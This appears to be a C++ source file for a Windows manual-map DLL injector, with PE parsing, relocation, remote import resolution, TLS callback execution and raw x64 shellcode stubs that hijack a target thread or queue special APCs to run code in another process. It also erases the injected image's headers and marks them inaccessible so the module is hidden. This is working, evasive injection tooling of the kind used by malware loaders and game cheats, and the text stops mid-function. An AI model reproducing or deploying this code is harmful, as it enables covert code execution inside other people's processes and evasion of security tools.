#include <qmem/injector.hpp>
#include <iostream>
#include <fstream>
#include <stdexcept>
#include <cstring>
#include <algorithm>
#include <cwctype>
#include <chrono>
#include <intrin.h>

namespace qmem {

namespace {

constexpr size_t kMaxTlsCallbacks = 64;
constexpr size_t kMaxImportDescriptors = 512;
constexpr size_t kMaxThunksPerModule = 8192;

std::wstring AnsiToWide(const char* s) {
    if (!s || !*s) return {};
    // Prefer UTF-8 (common for paths); fall back to the system ANSI code page.
    int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, nullptr, 0);
    if (n <= 0) n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring out(static_cast<size_t>(n - 1), L'\0');
    if (n > 1) {
        if (MultiByteToWideChar(CP_UTF8, 0, s, -1, out.data(), n) <= 0)
            MultiByteToWideChar(CP_ACP, 0, s, -1, out.data(), n);
    }
    return out;
}

std::wstring NormalizeModuleName(const char* ansiName) {
    std::wstring w = AnsiToWide(ansiName);
    for (auto& c : w) c = static_cast<wchar_t>(towlower(c));
    if (w.size() < 4 || w.compare(w.size() - 4, 4, L".dll") != 0) {
        w += L".dll";
    }
    return w;
}

bool ReadCString(const uint8_t* image, size_t imageSize, size_t rva, std::string& out, size_t maxLen = 260) {
    if (rva >= imageSize) return false;
    size_t maxAvail = (std::min)(maxLen, imageSize - rva);
    size_t len = 0;
    while (len < maxAvail && image[rva + len] != 0) ++len;
    if (len == maxAvail && (rva + len >= imageSize || image[rva + len] != 0)) {
        // No NUL within bounds
        if (len == maxLen) {
            out.assign(reinterpret_cast<const char*>(image + rva), len);
            return true;
        }
        return false;
    }
    out.assign(reinterpret_cast<const char*>(image + rva), len);
    return true;
}

} // namespace

bool Injector::RvaInImage(size_t rva, size_t size, size_t imageSize) {
    if (size == 0) return rva <= imageSize;
    return rva <= imageSize && size <= imageSize - rva;
}

bool Injector::DirInImage(const IMAGE_DATA_DIRECTORY& dir, size_t imageSize) {
    if (!dir.VirtualAddress || !dir.Size) return true;
    return RvaInImage(dir.VirtualAddress, dir.Size, imageSize);
}

bool Injector::InjectLoadLibrary(MemoryManager& mm, HANDLE hProcess, const std::string& dllPath) {
    std::wstring wide = AnsiToWide(dllPath.c_str());
    if (wide.empty()) return false;
    MemoryManager localMm(hProcess);
    MemoryManager& use = (hProcess && hProcess != mm.Process() && hProcess != GetCurrentProcess())
                             ? localMm : mm;
    return use.LoadRemoteModule(wide.c_str()) != nullptr;
}

Injector::PEHeader Injector::ParsePE(const std::vector<uint8_t>& buffer) {
    if (buffer.size() < sizeof(IMAGE_DOS_HEADER)) {
        throw std::runtime_error("File too small for DOS header");
    }

    PEHeader header{};
    header.dos_header = reinterpret_cast<PIMAGE_DOS_HEADER>(const_cast<uint8_t*>(buffer.data()));
    if (header.dos_header->e_magic != IMAGE_DOS_SIGNATURE) {
        throw std::runtime_error("Invalid DOS signature");
    }

    LONG lfanew = header.dos_header->e_lfanew;
    if (lfanew < 0 || static_cast<size_t>(lfanew) > buffer.size() ||
        buffer.size() - static_cast<size_t>(lfanew) < sizeof(IMAGE_NT_HEADERS64)) {
        throw std::runtime_error("Invalid e_lfanew");
    }

    header.nt_headers = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        const_cast<uint8_t*>(buffer.data() + static_cast<size_t>(lfanew)));
    if (header.nt_headers->Signature != IMAGE_NT_SIGNATURE) {
        throw std::runtime_error("Invalid NT signature");
    }

    if (header.nt_headers->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        throw std::runtime_error("Expected x64 PE image");
    }

    if (header.nt_headers->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        throw std::runtime_error("Expected PE32+ optional header");
    }

    // Ensure section table fits in the file buffer
    size_t sectionsOff = static_cast<size_t>(lfanew) + offsetof(IMAGE_NT_HEADERS64, OptionalHeader) +
                         header.nt_headers->FileHeader.SizeOfOptionalHeader;
    size_t sectionsSize = static_cast<size_t>(header.nt_headers->FileHeader.NumberOfSections) *
                          sizeof(IMAGE_SECTION_HEADER);
    if (sectionsOff > buffer.size() || sectionsSize > buffer.size() - sectionsOff) {
        throw std::runtime_error("Section table out of bounds");
    }

    return header;
}

void Injector::MapSections(std::vector<uint8_t>& localImage, const std::vector<uint8_t>& file, PIMAGE_NT_HEADERS64 nt) {
    size_t headerSize = (std::min)(static_cast<size_t>(nt->OptionalHeader.SizeOfHeaders), file.size());
    std::memcpy(localImage.data(), file.data(), headerSize);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        if (section[i].SizeOfRawData == 0) continue;

        size_t destOffset = section[i].VirtualAddress;
        size_t srcOffset = section[i].PointerToRawData;
        size_t copySize = section[i].SizeOfRawData;

        if (srcOffset > file.size() || copySize > file.size() - srcOffset) {
            throw std::runtime_error("Section raw data out of file bounds");
        }
        if (destOffset > localImage.size() || copySize > localImage.size() - destOffset) {
            throw std::runtime_error("Section exceeds SizeOfImage");
        }

        std::memcpy(localImage.data() + destOffset, file.data() + srcOffset, copySize);
    }
}

bool Injector::ApplyRelocations(std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt, uintptr_t delta) {
    if (delta == 0) return true;

    const auto& relocDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (relocDir.Size == 0 || relocDir.VirtualAddress == 0) return false;
    if (!DirInImage(relocDir, localImage.size())) return false;

    auto* reloc = reinterpret_cast<PIMAGE_BASE_RELOCATION>(localImage.data() + relocDir.VirtualAddress);
    auto* relocEnd = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
        reinterpret_cast<uint8_t*>(reloc) + relocDir.Size);

    while (reloc < relocEnd) {
        if (reloc->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) return false;
        if (reinterpret_cast<uint8_t*>(reloc) + reloc->SizeOfBlock > reinterpret_cast<uint8_t*>(relocEnd)) {
            return false;
        }
        if (reloc->VirtualAddress == 0) {
            // Empty/padding block — skip, do not stop scanning
            reloc = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
                reinterpret_cast<uint8_t*>(reloc) + reloc->SizeOfBlock);
            continue;
        }

        DWORD entryCount = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        auto* entries = reinterpret_cast<WORD*>(reloc + 1);

        for (DWORD i = 0; i < entryCount; ++i) {
            WORD type = entries[i] >> 12;
            WORD offset = entries[i] & 0x0FFF;
            size_t patchOff = static_cast<size_t>(reloc->VirtualAddress) + offset;

            switch (type) {
            case IMAGE_REL_BASED_ABSOLUTE:
                break;
            case IMAGE_REL_BASED_HIGHLOW:
                if (!RvaInImage(patchOff, sizeof(uint32_t), localImage.size())) return false;
                *reinterpret_cast<uint32_t*>(localImage.data() + patchOff) += static_cast<uint32_t>(delta);
                break;
            case IMAGE_REL_BASED_DIR64:
                if (!RvaInImage(patchOff, sizeof(uint64_t), localImage.size())) return false;
                *reinterpret_cast<uint64_t*>(localImage.data() + patchOff) += delta;
                break;
            default:
                return false;
            }
        }

        reloc = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
            reinterpret_cast<uint8_t*>(reloc) + reloc->SizeOfBlock);
    }

    return true;
}

void* Injector::ResolveRemoteProc(MemoryManager& mm, void* moduleBase, PIMAGE_THUNK_DATA64 thunk,
                                  const uint8_t* localImage, size_t imageSize) {
    if (IMAGE_SNAP_BY_ORDINAL64(thunk->u1.Ordinal)) {
        return mm.GetRemoteExport(moduleBase, static_cast<WORD>(IMAGE_ORDINAL64(thunk->u1.Ordinal)));
    }

    size_t byNameRva = static_cast<size_t>(thunk->u1.AddressOfData);
    // Hint (WORD) + at least 1 char + NUL
    if (!RvaInImage(byNameRva, sizeof(WORD) + 2, imageSize)) return nullptr;

    auto* byName = reinterpret_cast<const IMAGE_IMPORT_BY_NAME*>(localImage + byNameRva);
    size_t nameOff = byNameRva + offsetof(IMAGE_IMPORT_BY_NAME, Name);
    bool terminated = false;
    for (size_t i = nameOff; i < imageSize; ++i) {
        if (localImage[i] == 0) {
            terminated = true;
            break;
        }
        if (i - nameOff > 512) break;
    }
    if (!terminated) return nullptr;

    return mm.GetRemoteExport(moduleBase, reinterpret_cast<const char*>(byName->Name));
}

bool Injector::ResolveThunkTable(MemoryManager& mm, void* moduleBase, std::vector<uint8_t>& localImage,
                                 DWORD namesRva, DWORD iatRva) {
    if (!RvaInImage(namesRva, sizeof(IMAGE_THUNK_DATA64), localImage.size())) return false;
    if (!RvaInImage(iatRva, sizeof(IMAGE_THUNK_DATA64), localImage.size())) return false;

    auto* names = reinterpret_cast<PIMAGE_THUNK_DATA64>(localImage.data() + namesRva);
    auto* iat = reinterpret_cast<PIMAGE_THUNK_DATA64>(localImage.data() + iatRva);

    for (size_t ti = 0; ti < kMaxThunksPerModule; ++ti, ++names, ++iat) {
        size_t nameOff = static_cast<size_t>(reinterpret_cast<uint8_t*>(names) - localImage.data());
        size_t iatOff = static_cast<size_t>(reinterpret_cast<uint8_t*>(iat) - localImage.data());
        if (!RvaInImage(nameOff, sizeof(IMAGE_THUNK_DATA64), localImage.size())) return false;
        if (!RvaInImage(iatOff, sizeof(IMAGE_THUNK_DATA64), localImage.size())) return false;
        if (names->u1.AddressOfData == 0) return true;

        void* fn = ResolveRemoteProc(mm, moduleBase, names, localImage.data(), localImage.size());
        if (!fn) return false;
        iat->u1.Function = reinterpret_cast<ULONGLONG>(fn);
    }
    return false; // unterminated thunk list
}

bool Injector::ResolveImportsRemote(MemoryManager& mm, std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt) {
    const auto& importDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!importDir.VirtualAddress || !importDir.Size) return true;
    if (!DirInImage(importDir, localImage.size())) return false;

    size_t dirEnd = static_cast<size_t>(importDir.VirtualAddress) + importDir.Size;
    auto* importDesc = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(localImage.data() + importDir.VirtualAddress);
    bool sawTerminator = false;

    for (size_t di = 0; di < kMaxImportDescriptors; ++di, ++importDesc) {
        if (reinterpret_cast<uint8_t*>(importDesc + 1) > localImage.data() + dirEnd) return false;
        if (importDesc->Name == 0) {
            sawTerminator = true;
            break;
        }

        std::string modName;
        if (!ReadCString(localImage.data(), localImage.size(), importDesc->Name, modName)) return false;

        void* hMod = mm.LoadRemoteModule(NormalizeModuleName(modName.c_str()).c_str());
        if (!hMod) {
            std::cerr << "[-] Failed to load remote module: " << modName << std::endl;
            return false;
        }

        DWORD oftRva = importDesc->OriginalFirstThunk ? importDesc->OriginalFirstThunk : importDesc->FirstThunk;
        if (!ResolveThunkTable(mm, hMod, localImage, oftRva, importDesc->FirstThunk)) return false;
    }
    return sawTerminator;
}

bool Injector::ResolveDelayImportsRemote(MemoryManager& mm, std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt) {
    const auto& delayDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    if (!delayDir.VirtualAddress || !delayDir.Size) return true;
    if (!DirInImage(delayDir, localImage.size())) return false;

    size_t dirEnd = static_cast<size_t>(delayDir.VirtualAddress) + delayDir.Size;
    auto* desc = reinterpret_cast<PIMAGE_DELAYLOAD_DESCRIPTOR>(localImage.data() + delayDir.VirtualAddress);
    bool sawTerminator = false;

    for (size_t di = 0; di < kMaxImportDescriptors; ++di, ++desc) {
        if (reinterpret_cast<uint8_t*>(desc + 1) > localImage.data() + dirEnd) return false;
        if (desc->DllNameRVA == 0) {
            sawTerminator = true;
            break;
        }

        std::string modName;
        if (!ReadCString(localImage.data(), localImage.size(), desc->DllNameRVA, modName)) return false;

        void* hMod = mm.LoadRemoteModule(NormalizeModuleName(modName.c_str()).c_str());
        if (!hMod) {
            std::cerr << "[-] Failed to load delay module: " << modName << std::endl;
            return false;
        }

        if (desc->ModuleHandleRVA) {
            if (!RvaInImage(desc->ModuleHandleRVA, sizeof(HMODULE), localImage.size())) return false;
            *reinterpret_cast<HMODULE*>(localImage.data() + desc->ModuleHandleRVA) =
                reinterpret_cast<HMODULE>(hMod);
        }

        if (!ResolveThunkTable(mm, hMod, localImage, desc->ImportNameTableRVA, desc->ImportAddressTableRVA)) {
            return false;
        }
    }
    return sawTerminator;
}

Protection Injector::SectionProtection(DWORD characteristics) {
    const bool exec = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    const bool read = (characteristics & IMAGE_SCN_MEM_READ) != 0;
    const bool write = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;

    if (exec && write) return Protection::ExecuteReadWrite;
    if (exec && read) return Protection::ExecuteRead;
    if (exec) return Protection::Execute;
    if (write) return Protection::ReadWrite;
    if (read) return Protection::ReadOnly;
    return Protection::NoAccess;
}

bool Injector::RunTlsCallbacks(MemoryManager& mm, void* remoteBase,
                               const std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt) {
    const auto& tlsDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!tlsDir.VirtualAddress || !tlsDir.Size) return true;
    if (!DirInImage(tlsDir, localImage.size())) return false;
    if (tlsDir.Size < sizeof(IMAGE_TLS_DIRECTORY64)) return false;

    auto* tls = reinterpret_cast<const IMAGE_TLS_DIRECTORY64*>(localImage.data() + tlsDir.VirtualAddress);
    if (!tls->AddressOfCallBacks) return true;

    uintptr_t remoteBaseU = reinterpret_cast<uintptr_t>(remoteBase);
    if (tls->AddressOfCallBacks < remoteBaseU) return false;

    size_t cbOff = static_cast<size_t>(tls->AddressOfCallBacks - remoteBaseU);
    if (!RvaInImage(cbOff, sizeof(ULONGLONG), localImage.size())) return false;

    const ULONGLONG* cbs = reinterpret_cast<const ULONGLONG*>(localImage.data() + cbOff);
    for (size_t i = 0; i < kMaxTlsCallbacks; ++i) {
        size_t entryOff = cbOff + i * sizeof(ULONGLONG);
        if (!RvaInImage(entryOff, sizeof(ULONGLONG), localImage.size())) return false;
        if (cbs[i] == 0) return true;

        ULONG_PTR ignored = 0;
        if (!mm.RemoteCall(reinterpret_cast<void*>(static_cast<uintptr_t>(cbs[i])), &ignored,
                           reinterpret_cast<ULONG_PTR>(remoteBase),
                           DLL_PROCESS_ATTACH, 0)) {
            return false;
        }
    }
    return false; // unterminated callback list
}

bool Injector::RegisterExceptionTable(MemoryManager& mm, void* remoteBase, PIMAGE_NT_HEADERS64 nt) {
    const auto& exDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (!exDir.VirtualAddress || !exDir.Size) return true;
    if (exDir.VirtualAddress > nt->OptionalHeader.SizeOfImage ||
        exDir.Size > nt->OptionalHeader.SizeOfImage - exDir.VirtualAddress) return false;

    void* ntdll = mm.GetRemoteModule(L"ntdll.dll");
    if (!ntdll) return false;

    void* pAdd = mm.GetRemoteExport(ntdll, "RtlAddFunctionTable");
    if (!pAdd) return false;

    void* table = static_cast<uint8_t*>(remoteBase) + exDir.VirtualAddress;
    DWORD count = exDir.Size / sizeof(RUNTIME_FUNCTION);

    ULONG_PTR ok = 0;
    if (!mm.RemoteCall(pAdd, &ok,
                       reinterpret_cast<ULONG_PTR>(table),
                       count,
                       reinterpret_cast<ULONG_PTR>(remoteBase))) {
        return false;
    }
    return ok != 0;
}

bool Injector::RegisterVehFallback(MemoryManager& mm, void* remoteBase, size_t imageSize) {
    // Position-independent VEH: if ExceptionAddress in [base, end) → CONTINUE_SEARCH (0),
    // else CONTINUE_SEARCH (0). Bounds check documents ownership; RtlAddFunctionTable remains
    // primary for SEH. VEH ensures a handler is present when function-table reg fails/partial.
    //
    // RCX = EXCEPTION_POINTERS*
    // mov rax, [rcx]           ; ExceptionRecord*
    // mov rax, [rax+10h]       ; ExceptionAddress
    // mov r8,  imm64_base
    // mov r9,  imm64_end
    // cmp rax, r8 / jb out
    // cmp rax, r9 / jae out
    // out: xor eax,eax / ret
#pragma pack(push, 1)
    struct VehStub {
        uint8_t  ldRec[3]{ 0x48, 0x8B, 0x01 };                 // mov rax, [rcx]
        uint8_t  ldAddr[4]{ 0x48, 0x8B, 0x40, 0x10 };          // mov rax, [rax+0x10]
        uint8_t  movR8[2]{ 0x49, 0xB8 }; uint64_t base = 0;    // mov r8, base
        uint8_t  movR9[2]{ 0x49, 0xB9 }; uint64_t end = 0;     // mov r9, end
        uint8_t  cmpR8[3]{ 0x4C, 0x39, 0xC0 };                 // cmp rax, r8
        uint8_t  jbOut[2]{ 0x72, 0x05 };                       // jb out (+5 → xor)
        uint8_t  cmpR9[3]{ 0x4C, 0x39, 0xC8 };                 // cmp rax, r9
        uint8_t  jaeOut[2]{ 0x73, 0x00 };                      // jae out (patched)
        uint8_t  xorEax[2]{ 0x31, 0xC0 };                      // xor eax, eax
        uint8_t  ret{ 0xC3 };
    };
#pragma pack(pop)

    VehStub stub{};
    stub.base = reinterpret_cast<uint64_t>(remoteBase);
    stub.end = stub.base + imageSize;
    // jae target: offset from after jaeOut to xorEax
    stub.jaeOut[1] = static_cast<uint8_t>(
        reinterpret_cast<uint8_t*>(&stub.xorEax) - (reinterpret_cast<uint8_t*>(&stub.jaeOut) + 2));

    void* remote = mm.Alloc(sizeof(stub), Protection::ReadWrite);
    if (!remote) return false;
    if (!mm.Write(remote, &stub, sizeof(stub)) ||
        !mm.Protect(remote, sizeof(stub), Protection::ExecuteRead)) {
        mm.Dealloc(remote);
        return false;
    }

    void* ntdll = mm.GetRemoteModule(L"ntdll.dll");
    if (!ntdll) {
        mm.Dealloc(remote);
        return false;
    }
    void* pAdd = mm.GetRemoteExport(ntdll, "RtlAddVectoredExceptionHandler");
    if (!pAdd) {
        mm.Dealloc(remote);
        return false;
    }

    ULONG_PTR handle = 0;
    // FirstHandler = 1
    if (!mm.RemoteCall(pAdd, &handle, 1, reinterpret_cast<ULONG_PTR>(remote))) {
        mm.Dealloc(remote);
        return false;
    }
    // Handler stub intentionally leaked for process lifetime (same as RtlAddFunctionTable tables).
    return handle != 0;
}

bool Injector::InitSecurityCookie(std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt,
                                  void* remoteBase) {
    const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    if (!dir.VirtualAddress || !dir.Size) return true;
    if (!DirInImage(dir, localImage.size())) return false;
    // Older/smaller load config — skip cookie if the field is not present
    if (dir.Size < offsetof(IMAGE_LOAD_CONFIG_DIRECTORY64, SecurityCookie) + sizeof(ULONGLONG))
        return true;

    auto* lc = reinterpret_cast<IMAGE_LOAD_CONFIG_DIRECTORY64*>(
        localImage.data() + dir.VirtualAddress);
    if (!lc->SecurityCookie) return true;

    uintptr_t cookieVa = static_cast<uintptr_t>(lc->SecurityCookie);
    uintptr_t base = reinterpret_cast<uintptr_t>(remoteBase);
    if (cookieVa < base || cookieVa + sizeof(uint64_t) > base + localImage.size()) {
        return false;
    }

    size_t off = cookieVa - base;
    uint64_t cookie = __rdtsc();
    cookie ^= GetCurrentProcessId();
    cookie ^= GetCurrentThreadId();
    cookie ^= (cookie << 16);
    // MSVC rejects tiny cookies
    if ((cookie & 0x0000FFFFFFFFFFFFULL) < 0x10000ULL) {
        cookie |= 0x10000ULL;
    }
    // Default cookie often has high bit encoded — match CRT-ish entropy
    cookie &= 0x0000FFFFFFFFFFFFULL;

    *reinterpret_cast<uint64_t*>(localImage.data() + off) = cookie;
    return true;
}

bool Injector::EraseHeaders(MemoryManager& mm, void* remoteBase, PIMAGE_NT_HEADERS64 nt) {
    size_t hdrSize = nt->OptionalHeader.SizeOfHeaders;
    if (hdrSize == 0) return true;

    if (!mm.Protect(remoteBase, hdrSize, Protection::ReadWrite)) return false;

    std::vector<uint8_t> zeros(hdrSize, 0);
    if (!mm.Write(remoteBase, zeros.data(), hdrSize)) return false;

    // Hide headers: NoAccess (or ReadOnly if target probes)
    return mm.Protect(remoteBase, hdrSize, Protection::NoAccess);
}

bool Injector::CallDllMain(MemoryManager& mm, void* remoteBase, void* entryPoint) {
    ULONG_PTR result = 0;
    if (!mm.RemoteCall(entryPoint, &result,
                       reinterpret_cast<ULONG_PTR>(remoteBase),
                       DLL_PROCESS_ATTACH,
                       0)) {
        return false;
    }
    return result != 0;
}

DWORD Injector::ProcessIdOf(HANDLE hProcess) {
    if (!hProcess || hProcess == GetCurrentProcess()) {
        return GetCurrentProcessId();
    }
    return GetProcessId(hProcess);
}

HANDLE Injector::FindTargetThread(HANDLE hProcess) {
    DWORD pid = ProcessIdOf(hProcess);
    if (!pid) return nullptr;

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return nullptr;

    THREADENTRY32 te{};
    te.dwSize = sizeof(te);
    HANDLE best = nullptr;

    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;
            // Prefer a non-current thread when injecting into self
            if (te.th32ThreadID == GetCurrentThreadId()) continue;

            HANDLE hThread = OpenThread(
                THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |
                    THREAD_QUERY_INFORMATION | THREAD_SET_INFORMATION,
                FALSE,
                te.th32ThreadID);
            if (hThread) {
                best = hThread;
                break;
            }
        } while (Thread32Next(snap, &te));
    }

    CloseHandle(snap);
    return best;
}

namespace {

#pragma pack(push, 1)
// Call remoteFn(a1,a2,a3), signal doneFlag=1, jump back to original RIP.
// All GPRs are saved/restored so the thread resumes with its original registers.
struct HijackCallStub {
    uint8_t  saveRsp[3]{ 0x49, 0x89, 0xE3 };                 // mov r11, rsp
    uint8_t  alignRsp[4]{ 0x48, 0x83, 0xE4, 0xF0 };          // and rsp, -16
    uint8_t  shadow[4]{ 0x48, 0x83, 0xEC, 0x20 };            // sub rsp, 0x20
    uint8_t  pushRax{ 0x50 };
    uint8_t  pushRbx{ 0x53 };
    uint8_t  pushRcx{ 0x51 };
    uint8_t  pushRdx{ 0x52 };
    uint8_t  pushRsi{ 0x56 };
    uint8_t  pushRdi{ 0x57 };
    uint8_t  pushR8[2]{ 0x41, 0x50 };
    uint8_t  pushR9[2]{ 0x41, 0x51 };
    uint8_t  pushR10[2]{ 0x41, 0x52 };
    uint8_t  pushR11[2]{ 0x41, 0x53 };
    uint8_t  b0[2]{ 0x48, 0xB9 }; uint64_t rcx = 0;          // mov rcx, a1
    uint8_t  b1[2]{ 0x48, 0xBA }; uint64_t rdx = 0;          // mov rdx, a2
    uint8_t  b2[2]{ 0x49, 0xB8 }; uint64_t r8 = 0;           // mov r8, a3
    uint8_t  b3[2]{ 0x49, 0xBA }; uint64_t fn = 0;           // mov r10, fn
    uint8_t  callFn[3]{ 0x41, 0xFF, 0xD2 };                  // call r10
    uint8_t  popR11[2]{ 0x41, 0x5B };
    uint8_t  popR10[2]{ 0x41, 0x5A };
    uint8_t  popR9[2]{ 0x41, 0x59 };
    uint8_t  popR8[2]{ 0x41, 0x58 };
    uint8_t  popRdi{ 0x5F };
    uint8_t  popRsi{ 0x5E };
    uint8_t  popRdx{ 0x5A };
    uint8_t  popRcx{ 0x59 };
    uint8_t  popRbx{ 0x5B };
    uint8_t  popRax{ 0x58 };
    uint8_t  restoreRsp[3]{ 0x4C, 0x89, 0xDC };              // mov rsp, r11 (original rsp)
    uint8_t  movDone[2]{ 0x48, 0xB8 }; uint64_t done = 0;    // mov rax, doneFlag
    uint8_t  storeDone[7]{ 0x48, 0xC7, 0x00, 0x01, 0x00, 0x00, 0x00 }; // mov qword [rax], 1
    uint8_t  b7[2]{ 0x48, 0xB8 }; uint64_t rip = 0;          // mov rax, origRip
    uint8_t  jmpRax[2]{ 0xFF, 0xE0 };                        // jmp rax
};

// APC wrapper: call fn, signal done, ret.
struct ApcCallStub {
    uint8_t  b0[2]{ 0x48, 0xB9 }; uint64_t rcx = 0;
    uint8_t  b1[2]{ 0x48, 0xBA }; uint64_t rdx = 0;
    uint8_t  b2[2]{ 0x49, 0xB8 }; uint64_t r8 = 0;
    uint8_t  b3[2]{ 0x49, 0xBA }; uint64_t fn = 0;
    uint8_t  b4[4]{ 0x48, 0x83, 0xEC, 0x28 };
    uint8_t  b5[3]{ 0x41, 0xFF, 0xD2 };
    uint8_t  b6[4]{ 0x48, 0x83, 0xC4, 0x28 };
    uint8_t  movDone[2]{ 0x48, 0xB8 }; uint64_t done = 0;
    uint8_t  storeDone[7]{ 0x48, 0xC7, 0x00, 0x01, 0x00, 0x00, 0x00 };
    uint8_t  ret{ 0xC3 };
};
#pragma pack(pop)

// QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC — fires without alertable wait (Win10 19H1+)
constexpr ULONG kSpecialUserApc = 0x1;

bool ReadRemoteImageSize(MemoryManager& mm, void* moduleBase, size_t& outSize) {
    IMAGE_DOS_HEADER dos{};
    if (!mm.Read(moduleBase, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE) {
        return false;
    }
    IMAGE_NT_HEADERS64 nt{};
    if (!mm.Read(static_cast<uint8_t*>(moduleBase) + dos.e_lfanew, &nt, sizeof(nt))) {
        return false;
    }
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return false;
    }
    outSize = nt.OptionalHeader.SizeOfImage;
    return outSize != 0;
}

} // namespace

namespace {

void* LocalLoadModule(const std::wstring& name) {
    HMODULE m = GetModuleHandleW(name.c_str());
    if (m) return m;
    return LoadLibraryW(name.c_str());
}

void* LocalResolveProc(HMODULE mod, PIMAGE_THUNK_DATA64 thunk, const uint8_t* image, size_t imageSize) {
    if (IMAGE_SNAP_BY_ORDINAL64(thunk->u1.Ordinal)) {
        return reinterpret_cast<void*>(GetProcAddress(mod, MAKEINTRESOURCEA(IMAGE_ORDINAL64(thunk->u1.Ordinal))));
    }
    size_t byNameRva = static_cast<size_t>(thunk->u1.AddressOfData);
    if (byNameRva + sizeof(WORD) + 1 >= imageSize) return nullptr;
    auto* byName = reinterpret_cast<const IMAGE_IMPORT_BY_NAME*>(image + byNameRva);
    return reinterpret_cast<void*>(GetProcAddress(mod, reinterpret_cast<const char*>(byName->Name)));
}

bool ResolveThunkTableLocal(HMODULE mod, std::vector<uint8_t>& localImage, DWORD namesRva, DWORD iatRva) {
    if (namesRva + sizeof(IMAGE_THUNK_DATA64) > localImage.size()) return false;
    if (iatRva + sizeof(IMAGE_THUNK_DATA64) > localImage.size()) return false;
    auto* names = reinterpret_cast<PIMAGE_THUNK_DATA64>(localImage.data() + namesRva);
    auto* iat = reinterpret_cast<PIMAGE_THUNK_DATA64>(localImage.data() + iatRva);
    for (size_t ti = 0; ti < 8192; ++ti, ++names, ++iat) {
        size_t nameOff = static_cast<size_t>(reinterpret_cast<uint8_t*>(names) - localImage.data());
        size_t iatOff = static_cast<size_t>(reinterpret_cast<uint8_t*>(iat) - localImage.data());
        if (nameOff + sizeof(IMAGE_THUNK_DATA64) > localImage.size()) return false;
        if (iatOff + sizeof(IMAGE_THUNK_DATA64) > localImage.size()) return false;
        if (names->u1.AddressOfData == 0) return true;
        void* fn = LocalResolveProc(mod, names, localImage.data(), localImage.size());
        if (!fn) return false;
        iat->u1.Function = reinterpret_cast<ULONGLONG>(fn);
    }
    return false;
}

bool ResolveImportsLocalAslr(std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt) {
    const auto& importDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!importDir.VirtualAddress || !importDir.Size) return true;
    if (importDir.VirtualAddress > localImage.size() ||
        importDir.Size > localImage.size() - importDir.VirtualAddress) return false;
    size_t dirEnd = static_cast<size_t>(importDir.VirtualAddress) + importDir.Size;
    auto* desc = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(localImage.data() + importDir.VirtualAddress);
    bool sawTerminator = false;
    for (size_t di = 0; di < 512; ++di, ++desc) {
        if (reinterpret_cast<uint8_t*>(desc + 1) > localImage.data() + dirEnd) return false;
        if (desc->Name == 0) { sawTerminator = true; break; }
        std::string modName;
        if (!ReadCString(localImage.data(), localImage.size(), desc->Name, modName)) return false;
        HMODULE hMod = static_cast<HMODULE>(LocalLoadModule(NormalizeModuleName(modName.c_str())));
        if (!hMod) {
            std::cerr << "[-] LocalLoadModule failed: " << modName << std::endl;
            return false;
        }
        DWORD oft = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
        if (!ResolveThunkTableLocal(hMod, localImage, oft, desc->FirstThunk)) return false;
    }
    return sawTerminator;
}

bool ResolveDelayImportsLocalAslr(std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 nt) {
    const auto& delayDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    if (!delayDir.VirtualAddress || !delayDir.Size) return true;
    if (delayDir.VirtualAddress > localImage.size() ||
        delayDir.Size > localImage.size() - delayDir.VirtualAddress) return false;
    size_t dirEnd = static_cast<size_t>(delayDir.VirtualAddress) + delayDir.Size;
    auto* desc = reinterpret_cast<PIMAGE_DELAYLOAD_DESCRIPTOR>(localImage.data() + delayDir.VirtualAddress);
    bool sawTerminator = false;
    for (size_t di = 0; di < 512; ++di, ++desc) {
        if (reinterpret_cast<uint8_t*>(desc + 1) > localImage.data() + dirEnd) return false;
        if (desc->DllNameRVA == 0) { sawTerminator = true; break; }
        std::string modName;
